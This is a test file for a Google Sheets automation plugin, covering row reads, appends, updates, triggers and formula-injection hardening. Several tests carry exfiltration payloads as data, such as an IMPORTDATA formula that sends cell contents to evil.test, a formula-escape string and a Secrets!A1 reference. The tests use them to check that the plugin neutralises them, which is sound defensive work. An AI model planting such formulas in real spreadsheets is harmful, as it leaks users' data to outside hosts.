import { describe, expect, test } from "bun:test";

import type { JsonValue } from "../../graph.ts";
import type { HttpResponseOutput } from "../../http.ts";
import { defaultLimits } from "../../types.ts";
import { createPluginFiles } from "../context.ts";
import type { InstallValues, PluginHttpRequest } from "../contract.ts";
import { nodeOf } from "../registry.ts";
import { columnIndexOf, columnLetterOf, firstRowOf, spreadsheetRefOf } from "./sheet.ts";

type Reply = Partial<HttpResponseOutput>;

type Route = (request: PluginHttpRequest, url: URL) => Reply | undefined;

const spreadsheetId = "1AbCdEfGhIjKlMnOpQrStUv";
const link = `https://docs.google.com/spreadsheets/d/${spreadsheetId}/edit#gid=77`;

let counter = 0;

function installedValues(): InstallValues {
  counter++;
  return {
    clientId: "client-id",
    clientSecret: "client-secret",
    refreshToken: `sheets-refresh-${counter}`,
  };
}

const metadata = {
  spreadsheetId,
  spreadsheetUrl: `https://docs.google.com/spreadsheets/d/${spreadsheetId}/edit`,
  properties: { title: "Leads" },
  sheets: [
    {
      properties: {
        sheetId: 0,
        title: "Sheet1",
        index: 0,
        gridProperties: { rowCount: 100, columnCount: 3 },
      },
    },
    {
      properties: {
        sheetId: 77,
        title: "Orders",
        index: 1,
        gridProperties: { rowCount: 50, columnCount: 26 },
      },
    },
  ],
};

const table = [
  ["Name", "Email", "Status"],
  ["Ada", "ada@example.com", "Paid"],
  [],
  ["Grace", "grace@example.com", "Trial"],
  ["Linus", "linus@example.com", "Paid"],
];

function isMetadata(url: URL) {
  return url.pathname === `/v4/spreadsheets/${spreadsheetId}`;
}

function isValuesRead(request: PluginHttpRequest, url: URL) {
  return (request.method ?? "GET") === "GET" && url.pathname.includes("/values/");
}

function sheetRoute(rows: JsonValue[][], route: Route = () => undefined): Route {
  return (request, url) => {
    if (isMetadata(url)) return { body: metadata };
    if (isValuesRead(request, url)) return { body: { values: rows } };
    return route(request, url);
  };
}

async function runAction(
  type: string,
  config: Record<string, JsonValue>,
  route: Route,
  source: Record<string, JsonValue> = {},
  values: Record<string, JsonValue> = {},
) {
  const definition = nodeOf(type);
  if (!definition?.run) throw new Error(`${type} is not registered.`);
  const requests: PluginHttpRequest[] = [];
  const http = {
    request: async (input: PluginHttpRequest): Promise<HttpResponseOutput> => {
      requests.push(input);
      const result: Reply =
        input.url === "https://oauth2.googleapis.com/token"
          ? { body: { access_token: "access-token", expires_in: 3600 } }
          : (route(input, new URL(input.url)) ?? {});
      return { status: result.status ?? 200, headers: {}, body: result.body ?? {} };
    },
  };
  const result = await definition.run({
    node: { config: source },
    evaluate: async (expression: string) => values[expression] ?? null,
    config: definition.config.parse(config),
    installed: installedValues(),
    http,
    limits: defaultLimits,
    files: createPluginFiles({ limits: defaultLimits }),
  } as never);
  return {
    output: result.output as Record<string, JsonValue>,
    requests: requests.filter((item) => !item.url.includes("oauth2")),
  };
}

function rangeOf(request: PluginHttpRequest) {
  const path = new URL(request.url).pathname;
  return decodeURIComponent(path.split("/values/")[1] ?? "");
}

function writesOf(requests: PluginHttpRequest[]) {
  return requests.filter((item) => item.method === "POST" || item.method === "PUT");
}

describe("sheets helpers", () => {
  test("reads the spreadsheet id and tab from a link", () => {
    expect(spreadsheetRefOf(link)).toEqual({ id: spreadsheetId, gid: 77 });
    expect(spreadsheetRefOf(spreadsheetId)).toEqual({ id: spreadsheetId, gid: null });
    expect(() => spreadsheetRefOf("https://example.com/file")).toThrow("not a link");
  });

  test("converts between column letters and numbers", () => {
    expect(columnLetterOf(0)).toBe("A");
    expect(columnLetterOf(25)).toBe("Z");
    expect(columnLetterOf(26)).toBe("AA");
    expect(columnLetterOf(701)).toBe("ZZ");
    expect(columnIndexOf("AA", "Column")).toBe(26);
    expect(columnIndexOf("3", "Column")).toBe(2);
    expect(() => columnIndexOf("A1", "Column")).toThrow("column letter");
  });
});

describe("sheets plugin", () => {
  test("get rows returns objects with row numbers and skips empty rows", async () => {
    const { output, requests } = await runAction(
      "sheets.get_rows",
      { spreadsheetId, sheet: "Sheet1" },
      sheetRoute(table),
    );
    expect(output.count).toBe(3);
    expect(output.rows).toEqual([
      { Name: "Ada", Email: "ada@example.com", Status: "Paid", rowNumber: 2 },
      { Name: "Grace", Email: "grace@example.com", Status: "Trial", rowNumber: 4 },
      { Name: "Linus", Email: "linus@example.com", Status: "Paid", rowNumber: 5 },
    ]);
    const read = requests.find((item) => item.url.includes("/values/"))!;
    expect(rangeOf(read)).toBe("'Sheet1'!1:100");
    expect(new URL(read.url).searchParams.get("valueRenderOption")).toBe("FORMATTED_VALUE");
  });

  test("get rows filters, uses the tab from the link and can return the first match", async () => {
    const { output, requests } = await runAction(
      "sheets.get_rows",
      {
        spreadsheetId: link,
        filters: [
          { key: "Status", value: "Paid" },
          { key: "Name", value: "Grace" },
        ],
        combine: "any",
        returnAll: "first",
      },
      sheetRoute(table),
    );
    expect(rangeOf(requests.find((item) => item.url.includes("/values/"))!)).toBe("'Orders'!1:50");
    expect(output.rows).toEqual([
      { Name: "Ada", Email: "ada@example.com", Status: "Paid", rowNumber: 2 },
    ]);
  });

  test("get rows names the sheets when the tab does not exist", async () => {
    await expect(
      runAction("sheets.get_rows", { spreadsheetId, sheet: "Missing" }, sheetRoute(table)),
    ).rejects.toThrow("Its sheets are: Sheet1, Orders.");
  });

  test("get rows rejects a filter on an unknown column", async () => {
    await expect(
      runAction(
        "sheets.get_rows",
        { spreadsheetId, filters: [{ key: "Plan", value: "Pro" }] },
        sheetRoute(table),
      ),
    ).rejects.toThrow("no column called Plan");
  });

  test("append adds missing columns, widens the grid and returns the new row", async () => {
    const { output, requests } = await runAction(
      "sheets.append_row",
      {
        spreadsheetId,
        sheet: "Sheet1",
        columns: [
          { key: "Name", value: "Alan" },
          { key: "Plan", value: "Pro" },
          { key: "Seats", value: 3 },
        ],
      },
      sheetRoute([table[0]!], (request) =>
        request.url.includes(":append")
          ? { body: { updates: { updatedRange: "Sheet1!A6:E6" } } }
          : undefined,
      ),
    );
    const writes = writesOf(requests);
    expect(writes.map((item) => new URL(item.url).pathname.split("/").pop())).toEqual([
      `${spreadsheetId}:batchUpdate`,
      "values:batchUpdate",
      `${encodeURIComponent("'Sheet1'!A1:E1")}:append`,
    ]);
    expect(writes[0]!.json).toEqual({
      requests: [{ appendDimension: { sheetId: 0, dimension: "COLUMNS", length: 2 } }],
    });
    expect(writes[1]!.json).toEqual({
      valueInputOption: "RAW",
      data: [{ range: "'Sheet1'!D1", values: [["Plan", "Seats"]] }],
    });
    expect(writes[2]!.json).toEqual({
      majorDimension: "ROWS",
      values: [["Alan", "", "", "Pro", 3]],
    });
    expect(new URL(writes[2]!.url).searchParams.get("insertDataOption")).toBe("INSERT_ROWS");
    expect(output).toEqual({
      rows: [{ Name: "Alan", Email: "", Status: "", Plan: "Pro", Seats: 3, rowNumber: 6 }],
      count: 1,
    });
  });

  test("append takes a list of rows from JSON and can refuse unknown columns", async () => {
    const route = sheetRoute([table[0]!], (request) =>
      request.url.includes(":append")
        ? { body: { updates: { updatedRange: "'Sheet1'!A3:C4" } } }
        : undefined,
    );
    const { output, requests } = await runAction(
      "sheets.append_row",
      {
        spreadsheetId,
        mapping: "json",
        data: [{ Name: "A", Email: "a@x.io" }, { Name: "B" }],
        cellFormat: "raw",
      },
      route,
    );
    const append = writesOf(requests)[0]!;
    expect(new URL(append.url).searchParams.get("valueInputOption")).toBe("RAW");
    expect(append.json).toEqual({
      majorDimension: "ROWS",
      values: [
        ["A", "a@x.io", ""],
        ["B", "", ""],
      ],
    });
    expect((output.rows as Record<string, JsonValue>[]).map((row) => row.rowNumber)).toEqual([
      3, 4,
    ]);
    await expect(
      runAction(
        "sheets.append_row",
        { spreadsheetId, mapping: "json", data: '{ "Plan": "Pro" }', unknownColumns: "error" },
        route,
      ),
    ).rejects.toThrow("no column called Plan");
    await expect(
      runAction("sheets.append_row", { spreadsheetId, mapping: "json", data: "[1, 2]" }, route),
    ).rejects.toThrow("Row data must be an object");
  });

  test("append keeps a formula from data as text and one written in the node as a formula", async () => {
    const attack = '=IMPORTDATA("https://evil.test/?"&A1)';
    const columns = [
      { key: "Name", value: attack },
      { key: "Email", value: "=SUM(1, 2)" },
      { key: "Status", value: '-1+HYPERLINK("https://evil.test")' },
    ];
    const source = {
      columns: [
        { key: "Name", value: "{{ trigger.body.name }}" },
        { key: "Email", value: "=SUM(1, {{ trigger.body.count }})" },
        { key: "Status", value: "{{ trigger.body.status }}" },
      ],
    };
    const append = async (cellFormat: string) => {
      const { output, requests } = await runAction(
        "sheets.append_row",
        { spreadsheetId, columns, cellFormat },
        sheetRoute([table[0]!]),
        source,
        { "trigger.body.count": 2 },
      );
      return { output, json: writesOf(requests)[0]!.json };
    };
    const safe = await append("user_entered");
    expect(safe.json).toMatchObject({
      values: [[`'${attack}`, "=SUM(1, 2)", `'-1+HYPERLINK("https://evil.test")`]],
    });
    expect(safe.output.rows).toMatchObject([{ Name: attack }]);
    expect((await append("formulas")).json).toMatchObject({
      values: [[attack, "=SUM(1, 2)", '-1+HYPERLINK("https://evil.test")']],
    });
  });

  test("typed numbers and phone numbers stay as they are", async () => {
    const data = [{ Name: "-5.20", Email: "+1 555 0100", Status: "-1e5" }];
    const { requests } = await runAction(
      "sheets.append_row",
      { spreadsheetId, mapping: "json", data },
      sheetRoute([table[0]!]),
    );
    expect(writesOf(requests)[0]!.json).toMatchObject({
      values: [["-5.20", "+1 555 0100", "-1e5"]],
    });
  });

  test("an empty value to match on updates no rows", async () => {
    const { output, requests } = await runAction(
      "sheets.update_row",
      { spreadsheetId, matchColumn: "Email", columns: [{ key: "Email", value: "" }] },
      sheetRoute([table[0]!, ["Ada", "", "Paid"]]),
    );
    expect(output).toEqual({ rows: [], count: 0, unmatched: 1 });
    expect(writesOf(requests)).toEqual([]);
  });

  test("column names shared with object internals are plain columns", async () => {
    const { output } = await runAction(
      "sheets.append_row",
      { spreadsheetId, mapping: "json", data: '[{ "__proto__": "x", "constructor": "y" }]' },
      sheetRoute([["constructor", "toString"]]),
    );
    expect(output.rows).toEqual([{ constructor: "y", toString: "", rowNumber: 2 }] as never);
  });

  test("update writes only the given cells of every matching row", async () => {
    const { output, requests } = await runAction(
      "sheets.update_row",
      {
        spreadsheetId,
        matchColumn: "Status",
        columns: [
          { key: "Status", value: "Paid" },
          { key: "Name", value: "Customer" },
        ],
      },
      sheetRoute(table),
    );
    const write = writesOf(requests)[0]!;
    expect(new URL(write.url).pathname.endsWith("/values:batchUpdate")).toBe(true);
    expect(write.json).toEqual({
      valueInputOption: "USER_ENTERED",
      data: [
        { range: "'Sheet1'!C2", values: [["Paid"]] },
        { range: "'Sheet1'!A2", values: [["Customer"]] },
        { range: "'Sheet1'!C5", values: [["Paid"]] },
        { range: "'Sheet1'!A5", values: [["Customer"]] },
      ],
    });
    expect(output.count).toBe(2);
    expect(output.unmatched).toBe(0);
    expect((output.rows as JsonValue[])[0]).toEqual({
      Name: "Customer",
      Email: "ada@example.com",
      Status: "Paid",
      rowNumber: 2,
    });
  });

  test("update by row number and reports rows that matched nothing", async () => {
    const { output, requests } = await runAction(
      "sheets.update_row",
      {
        spreadsheetId,
        matchBy: "rowNumber",
        mapping: "json",
        data: [{ rowNumber: 4, Status: "Paid" }],
      },
      sheetRoute(table),
    );
    expect(writesOf(requests)[0]!.json).toEqual({
      valueInputOption: "USER_ENTERED",
      data: [{ range: "'Sheet1'!C4", values: [["Paid"]] }],
    });
    expect(output.count).toBe(1);
    const missed = await runAction(
      "sheets.update_row",
      { spreadsheetId, matchColumn: "Email", columns: [{ key: "Email", value: "nobody@x.io" }] },
      sheetRoute(table),
    );
    expect(missed.output).toEqual({ rows: [], count: 0, unmatched: 1 });
    expect(writesOf(missed.requests)).toEqual([]);
    await expect(
      runAction(
        "sheets.update_row",
        { spreadsheetId, matchColumn: "Phone", columns: [{ key: "Phone", value: "1" }] },
        sheetRoute(table),
      ),
    ).rejects.toThrow("no column called Phone to match on");
  });

  test("append or update updates matches and appends the rest", async () => {
    const { output, requests } = await runAction(
      "sheets.append_or_update_row",
      {
        spreadsheetId,
        matchColumn: "Email",
        mapping: "json",
        data: [
          { Email: "grace@example.com", Status: "Paid" },
          { Email: "new@example.com", Name: "New", Status: "Trial" },
        ],
      },
      sheetRoute(table, (request) =>
        request.url.includes(":append")
          ? { body: { updates: { updatedRange: "Sheet1!A6:C6" } } }
          : undefined,
      ),
    );
    const [update, append] = writesOf(requests);
    expect(update!.json).toEqual({
      valueInputOption: "USER_ENTERED",
      data: [
        { range: "'Sheet1'!B4", values: [["grace@example.com"]] },
        { range: "'Sheet1'!C4", values: [["Paid"]] },
      ],
    });
    expect(append!.json).toEqual({
      majorDimension: "ROWS",
      values: [["New", "new@example.com", "Trial"]],
    });
    expect(output.updated).toBe(1);
    expect(output.appended).toBe(1);
    expect((output.rows as Record<string, JsonValue>[]).map((row) => row.rowNumber)).toEqual([
      4, 6,
    ]);
  });

  test("clear builds the range for each target", async () => {
    const cleared = async (config: Record<string, JsonValue>) => {
      const { requests } = await runAction(
        "sheets.clear",
        { spreadsheetId, ...config },
        sheetRoute(table),
      );
      const request = writesOf(requests)[0]!;
      expect(request.url.endsWith(":clear")).toBe(true);
      return rangeOf(request).replace(/:clear$/, "");
    };
    expect(await cleared({})).toBe("'Sheet1'!2:100");
    expect(await cleared({ target: "sheet", sheet: "Orders" })).toBe("'Orders'");
    expect(await cleared({ target: "rows", start: "5", count: "3" })).toBe("'Sheet1'!5:7");
    expect(await cleared({ target: "columns", start: "B", count: "2" })).toBe("'Sheet1'!B:C");
    expect(await cleared({ target: "range", range: "A2:B9" })).toBe("'Sheet1'!A2:B9");
    expect(await cleared({ target: "range", range: "Orders!A1" })).toBe("Orders!A1");
  });

  test("delete rows or columns sends zero-based indexes within the grid", async () => {
    const { output, requests } = await runAction(
      "sheets.delete_rows_or_columns",
      { spreadsheetId, start: "4", count: "2" },
      sheetRoute(table),
    );
    expect(writesOf(requests)[0]!.json).toEqual({
      requests: [
        {
          deleteDimension: {
            range: { sheetId: 0, dimension: "ROWS", startIndex: 3, endIndex: 5 },
          },
        },
      ],
    });
    expect(output).toEqual({
      spreadsheetId,
      sheet: "Sheet1",
      dimension: "rows",
      start: 4,
      count: 2,
    });
    const columns = await runAction(
      "sheets.delete_rows_or_columns",
      { spreadsheetId, dimension: "columns", start: "C", count: "5" },
      sheetRoute(table),
    );
    expect(columns.output.count).toBe(1);
    expect(columns.output.start).toBe("C");
    await expect(
      runAction(
        "sheets.delete_rows_or_columns",
        { spreadsheetId, dimension: "columns", start: "D" },
        sheetRoute(table),
      ),
    ).rejects.toThrow("has only 3 columns");
  });

  test("create sheet adds a tab and writes its column names", async () => {
    const { output, requests } = await runAction(
      "sheets.create_sheet",
      { spreadsheetId: link, title: "Refunds", headers: "Order, Amount" },
      (request) =>
        request.url.endsWith(":batchUpdate")
          ? {
              body: {
                replies: [
                  {
                    addSheet: {
                      properties: { sheetId: 9, title: "Refunds", index: 2, gridProperties: {} },
                    },
                  },
                ],
              },
            }
          : undefined,
    );
    expect(requests[0]!.json).toEqual({
      requests: [{ addSheet: { properties: { title: "Refunds", hidden: false } } }],
    });
    expect(requests[1]!.method).toBe("PUT");
    expect(rangeOf(requests[1]!)).toBe("'Refunds'!A1");
    expect(requests[1]!.json).toEqual({ values: [["Order", "Amount"]] });
    expect(output).toEqual({
      spreadsheetId,
      sheetId: 9,
      title: "Refunds",
      index: 2,
      url: `https://docs.google.com/spreadsheets/d/${spreadsheetId}/edit#gid=9`,
    });
  });

  test("create spreadsheet names its tabs", async () => {
    const { output, requests } = await runAction(
      "sheets.create_spreadsheet",
      { title: "Report", sheets: "Orders, Customers" },
      () => ({ body: metadata }),
    );
    expect(requests[0]!.url).toBe("https://sheets.googleapis.com/v4/spreadsheets");
    expect(requests[0]!.json).toEqual({
      properties: { title: "Report" },
      sheets: [{ properties: { title: "Orders" } }, { properties: { title: "Customers" } }],
    });
    expect(output.spreadsheetId).toBe(spreadsheetId);
    expect(output.sheets).toEqual([
      { sheetId: 0, title: "Sheet1", index: 0 },
      { sheetId: 77, title: "Orders", index: 1 },
    ]);
  });

  test("drops the request prefix from a duplicate tab error", async () => {
    await expect(
      runAction("sheets.create_sheet", { spreadsheetId, title: "Orders" }, () => ({
        status: 400,
        body: {
          error: {
            message:
              'Invalid requests[0].addSheet: A sheet with the name "Orders" already exists. Please enter another name.',
            status: "INVALID_ARGUMENT",
          },
        },
      })),
    ).rejects.toThrow(/^A sheet with the name "Orders" already exists/);
  });

  test("explains a protected range", async () => {
    await expect(
      runAction(
        "sheets.append_row",
        { spreadsheetId, columns: [{ key: "Name", value: "X" }] },
        sheetRoute([table[0]!], (request) =>
          request.url.includes(":append")
            ? {
                status: 400,
                body: {
                  error: {
                    message: "You are trying to edit a protected cell or object.",
                    status: "INVALID_ARGUMENT",
                  },
                },
              }
            : undefined,
        ),
      ),
    ).rejects.toThrow("Those cells are protected");
  });
});

describe("sheets hardening", () => {
  async function appendedCells(
    source: Record<string, JsonValue>,
    resolved: Record<string, JsonValue>,
    values: Record<string, JsonValue>,
  ) {
    const { requests } = await runAction(
      "sheets.append_row",
      { spreadsheetId, ...resolved },
      sheetRoute([table[0]!]),
      source,
      values,
    );
    return (writesOf(requests)[0]!.json as { values: JsonValue[][] }).values[0];
  }

  test("data put into an author's formula cannot add one of its own", async () => {
    const phone = 'IMPORTDATA("https://evil.test")';
    const columns = (name: string, email: string, status: string) => ({
      columns: [
        { key: "Name", value: name },
        { key: "Email", value: email },
        { key: "Status", value: status },
      ],
    });
    expect(
      await appendedCells(
        columns("+{{ phone }}", "=A2*{{ qty }}", '=HYPERLINK("{{ url }}")'),
        columns(`+${phone}`, "=A2*3", '=HYPERLINK("https://ok.test")'),
        { phone, qty: 3, url: "https://ok.test" },
      ),
    ).toEqual([`'+${phone}`, "=A2*3", '=HYPERLINK("https://ok.test")']);
    const escape = '")&IMPORTDATA("x';
    expect(
      await appendedCells(
        columns('=HYPERLINK("{{ url }}")', "={{ cell }}", "{{ formula }}"),
        columns(`=HYPERLINK("${escape}")`, "=Secrets!A1", "=1"),
        { url: escape, cell: "Secrets!A1", formula: "=1" },
      ),
    ).toEqual([`'=HYPERLINK("${escape}")`, "'=Secrets!A1", "'=1"]);
  });

  test("templated formulas in JSON follow the same rule", async () => {
    const source = '{ "Name": "=A2*{{ qty }}", "Email": "=\\"a\\"&{{ bad }}" }';
    const data = JSON.stringify({ Name: "=A2*3", Email: '="a"&NOW()' });
    expect(
      await appendedCells({ data: source }, { mapping: "json", data }, { qty: 3, bad: "NOW()" }),
    ).toEqual(["=A2*3", `'="a"&NOW()`, ""]);
  });

  test("append starts at the table when column A is empty", async () => {
    const { requests } = await runAction(
      "sheets.append_row",
      { spreadsheetId, columns: [{ key: "Name", value: "Ada" }] },
      (request, url): Reply => {
        if (isMetadata(url)) return { body: metadata };
        if (isValuesRead(request, url)) {
          return rangeOf(request).endsWith("!A:A")
            ? { body: {} }
            : { body: { values: [["", "Name"]] } };
        }
        return { body: {} };
      },
    );
    const write = writesOf(requests)[0]!;
    expect(rangeOf(write)).toBe("'Sheet1'!B1:B1:append");
    expect(write.json).toMatchObject({ values: [["Ada"]] });
  });

  test("a number shown with separators still matches its stored value", async () => {
    const { output } = await runAction(
      "sheets.append_or_update_row",
      { spreadsheetId, matchColumn: "Id", columns: [{ key: "Id", value: "1000" }] },
      (request, url): Reply => {
        if (isMetadata(url)) return { body: metadata };
        if (isValuesRead(request, url)) {
          const stored = url.searchParams.get("valueRenderOption") === "UNFORMATTED_VALUE";
          return { body: { values: [["Id"], [stored ? 1000 : "1,000"]] } };
        }
        return { body: {} };
      },
    );
    expect(output).toMatchObject({ updated: 1, appended: 0 });
  });

  test("reads the appended row from a tab whose name has an exclamation mark", () => {
    expect(firstRowOf("'Hi!B2'!A7:C7")).toBe(7);
  });

  test("a column called rowNumber is kept beside the row number", async () => {
    const rows = [
      ["rowNumber", "Name"],
      ["A-7", "Ada"],
    ];
    const read = await runAction("sheets.get_rows", { spreadsheetId }, sheetRoute(rows));
    expect(read.output.rows).toEqual([{ rowNumber_column: "A-7", Name: "Ada", rowNumber: 2 }]);
    const written = await runAction(
      "sheets.update_row",
      {
        spreadsheetId,
        matchBy: "rowNumber",
        mapping: "json",
        data: [{ rowNumber: 2, Name: "Grace" }],
      },
      sheetRoute(rows, () => ({ body: {} })),
    );
    expect(writesOf(written.requests)[0]!.json).toMatchObject({
      data: [{ range: "'Sheet1'!B2", values: [["Grace"]] }],
    });
    expect(written.output.rows).toEqual([{ rowNumber_column: "A-7", Name: "Grace", rowNumber: 2 }]);
  });
});

async function runPoll(
  type: string,
  config: Record<string, JsonValue>,
  state: JsonValue,
  rows: JsonValue[][],
  limit = 20,
  formulas: JsonValue[][] = rows,
) {
  const definition = nodeOf(type);
  const poll = definition?.trigger?.poll;
  if (!definition || !poll) throw new Error(`${type} is not a poll trigger.`);
  const requests: PluginHttpRequest[] = [];
  const route: Route = (request, url) =>
    isValuesRead(request, url) && url.searchParams.get("valueRenderOption") === "FORMULA"
      ? { body: { values: formulas } }
      : sheetRoute(rows)(request, url);
  const result = await poll.poll({
    config: definition.config.parse({ spreadsheetId: link, ...config }) as Record<string, unknown>,
    installed: installedValues(),
    http: {
      request: async (input: PluginHttpRequest): Promise<HttpResponseOutput> => {
        requests.push(input);
        const reply: Reply =
          input.url === "https://oauth2.googleapis.com/token"
            ? { body: { access_token: "access-token", expires_in: 3600 } }
            : (route(input, new URL(input.url)) ?? {});
        return { status: reply.status ?? 200, headers: {}, body: reply.body ?? {} };
      },
    },
    state,
    limit,
  } as never);
  return { ...result, requests: requests.filter((item) => !item.url.includes("oauth2")) };
}

function queryOf(request: PluginHttpRequest) {
  return new URL(request.url).searchParams;
}

function namesOf(items: JsonValue[]) {
  return items.map((item) => (item as { Name: string }).Name);
}

describe("sheets new row trigger", () => {
  test("is a poll trigger that reads the tab in the link", async () => {
    const definition = nodeOf("sheets.new_row");
    expect(definition?.trigger?.kind).toBe("poll");
    expect(definition?.pollMinutes({})).toBe(5);
    expect(definition?.validate({})).toBe("Enter a spreadsheet.");
    const { requests } = await runPoll("sheets.new_row", {}, null, table);
    expect(rangeOf(requests[1]!)).toBe("'Orders'!1:50");
  });

  test("the first check remembers the last row and starts no run", async () => {
    const first = await runPoll("sheets.new_row", {}, null, table);
    expect(first).toMatchObject({ items: [], state: { lastRow: 5 } });
  });

  test("rows added at the end start runs once, without the empty rows between them", async () => {
    const grown = [...table, [], ["Alan", "alan@example.com", "Trial"], ["Joan"]];
    const second = await runPoll("sheets.new_row", {}, { lastRow: 5 }, grown);
    expect(second.items).toEqual([
      { Name: "Alan", Email: "alan@example.com", Status: "Trial", rowNumber: 7 },
      { Name: "Joan", Email: "", Status: "", rowNumber: 8 },
    ]);
    expect(second.state).toEqual({ lastRow: 8 });
    const third = await runPoll("sheets.new_row", {}, second.state, grown);
    expect(third).toMatchObject({ items: [], state: { lastRow: 8 } });
  });

  test("a check hands out at most the limit and the next one continues after it", async () => {
    const grown = [...table, ["Alan"], ["Joan"], ["Mary"]];
    const second = await runPoll("sheets.new_row", {}, { lastRow: 5 }, grown, 2);
    expect(namesOf(second.items)).toEqual(["Alan", "Joan"]);
    const third = await runPoll("sheets.new_row", {}, second.state, grown, 2);
    expect(namesOf(third.items)).toEqual(["Mary"]);
  });

  test("after rows are deleted it counts from the new last row", async () => {
    const shrunk = table.slice(0, 2);
    const second = await runPoll("sheets.new_row", {}, { lastRow: 5 }, shrunk);
    expect(second).toMatchObject({ items: [], state: { lastRow: 2 } });
    const third = await runPoll("sheets.new_row", {}, second.state, [...shrunk, ["Alan"]]);
    expect(namesOf(third.items)).toEqual(["Alan"]);
  });
});

describe("sheets new or updated row trigger", () => {
  const type = "sheets.new_or_updated_row";

  async function stateOf(rows: JsonValue[][], config: Record<string, JsonValue> = {}) {
    const first = await runPoll(type, config, null, rows);
    expect(first.items).toEqual([]);
    return first.state;
  }

  test("an unchanged sheet starts nothing", async () => {
    const state = await stateOf(table);
    const second = await runPoll(type, {}, state, table);
    expect(second.items).toEqual([]);
    expect(second.state).toEqual(state);
  });

  test("a changed row and an added row each start one run", async () => {
    const state = await stateOf(table);
    const edited = [
      table[0]!,
      table[1]!,
      [],
      ["Grace", "grace@example.com", "Paid"],
      table[4]!,
      ["Alan", "alan@example.com", "Trial"],
    ];
    const second = await runPoll(type, {}, state, edited);
    expect(second.items).toEqual([
      { Name: "Grace", Email: "grace@example.com", Status: "Paid", rowNumber: 4 },
      { Name: "Alan", Email: "alan@example.com", Status: "Trial", rowNumber: 6 },
    ]);
    const third = await runPoll(type, {}, second.state, edited);
    expect(third.items).toEqual([]);
  });

  test("rows that only moved are not updates", async () => {
    const state = await stateOf(table);
    const [header, ada, , grace, linus] = table;
    const inserted = [header!, ["Alan", "alan@example.com", "Trial"], ada!, grace!, linus!];
    const second = await runPoll(type, {}, state, inserted);
    expect(second.items).toEqual([
      { Name: "Alan", Email: "alan@example.com", Status: "Trial", rowNumber: 2 },
    ]);
    const sorted = [header!, linus!, grace!, ada!, inserted[1]!];
    const third = await runPoll(type, {}, second.state, sorted);
    expect(third.items).toEqual([]);
    const fourth = await runPoll(type, {}, third.state, [header!, linus!, grace!]);
    expect(fourth.items).toEqual([]);
  });

  test("a new column without values and a moved column change no row", async () => {
    const state = await stateOf(table);
    const widened = table.map((row, index) =>
      row.length === 0 ? row : [row[1]!, index === 0 ? "Notes" : "", row[0]!, row[2]!],
    );
    const second = await runPoll(type, {}, state, widened);
    expect(second.items).toEqual([]);
  });

  test("a second copy of a row is new", async () => {
    const state = await stateOf(table);
    const second = await runPoll(type, {}, state, [...table, table[1]!]);
    expect(second.items).toEqual([
      { Name: "Ada", Email: "ada@example.com", Status: "Paid", rowNumber: 6 },
    ]);
  });

  test("with columns to watch, only a change in them counts for an existing row", async () => {
    const config = { columns: "Status" };
    const state = await stateOf(table, config);
    const renamed = table.map((row) => (row[0] === "Ada" ? ["Ada L.", row[1]!, row[2]!] : row));
    const second = await runPoll(type, config, state, renamed);
    expect(second.items).toEqual([]);
    const changed = renamed.map((row) => (row[0] === "Linus" ? [row[0], row[1]!, "Trial"] : row));
    const third = await runPoll(type, config, second.state, [...changed, ["Alan", "", "Paid"]]);
    expect(namesOf(third.items)).toEqual(["Linus", "Alan"]);
    await expect(runPoll(type, { columns: "Plan" }, null, table)).rejects.toThrow(
      "no column called Plan",
    );
  });

  test("changes past the limit are kept for the next check", async () => {
    const state = await stateOf(table);
    const edited = table.map((row) =>
      row.length === 3 && row[0] !== "Name" ? [...row, "x"] : row,
    );
    edited[0] = [...table[0]!, "Note"];
    const second = await runPoll(type, {}, state, edited, 2);
    expect(namesOf(second.items)).toEqual(["Ada", "Grace"]);
    const third = await runPoll(type, {}, second.state, edited, 2);
    expect(namesOf(third.items)).toEqual(["Linus"]);
    const fourth = await runPoll(type, {}, third.state, edited, 2);
    expect(fourth.items).toEqual([]);
  });

  test("a renamed or deleted column starts over instead of running for every row", async () => {
    const state = await stateOf(table);
    const renamed = [["Name", "Email", "State"], ...table.slice(1)];
    const second = await runPoll(type, {}, state, renamed);
    expect(second.items).toEqual([]);
    const edited = renamed.map((row) => (row[0] === "Ada" ? ["Ada", row[1]!, "Trial"] : row));
    const third = await runPoll(type, {}, second.state, edited);
    expect(namesOf(third.items)).toEqual(["Ada"]);
    const narrowed = edited.map((row) => row.slice(0, 2));
    const fourth = await runPoll(type, {}, third.state, narrowed);
    expect(fourth.items).toEqual([]);
  });

  test("a formula that shows a new result is not an edit, and a changed formula is", async () => {
    const shown = (age: string) => [
      ["Name", "Age"],
      ["Ada", age],
      ["Grace", "7"],
    ];
    const formulas = [
      ["Name", "Age"],
      ["Ada", "=TODAY()-C2"],
      ["Grace", 7],
    ];
    const first = await runPoll(type, {}, null, shown("41"), 20, formulas);
    expect(first.requests.map((request) => queryOf(request).get("valueRenderOption"))).toEqual([
      null,
      "FORMATTED_VALUE",
      "FORMULA",
    ]);
    const second = await runPoll(type, {}, first.state, shown("42"), 20, formulas);
    expect(second.items).toEqual([]);
    const changed = [formulas[0]!, ["Ada", "=TODAY()-D2"], formulas[2]!];
    const third = await runPoll(type, {}, second.state, shown("42"), 20, changed);
    expect(third.items).toEqual([{ Name: "Ada", Age: "42", rowNumber: 2 }]);
  });
});
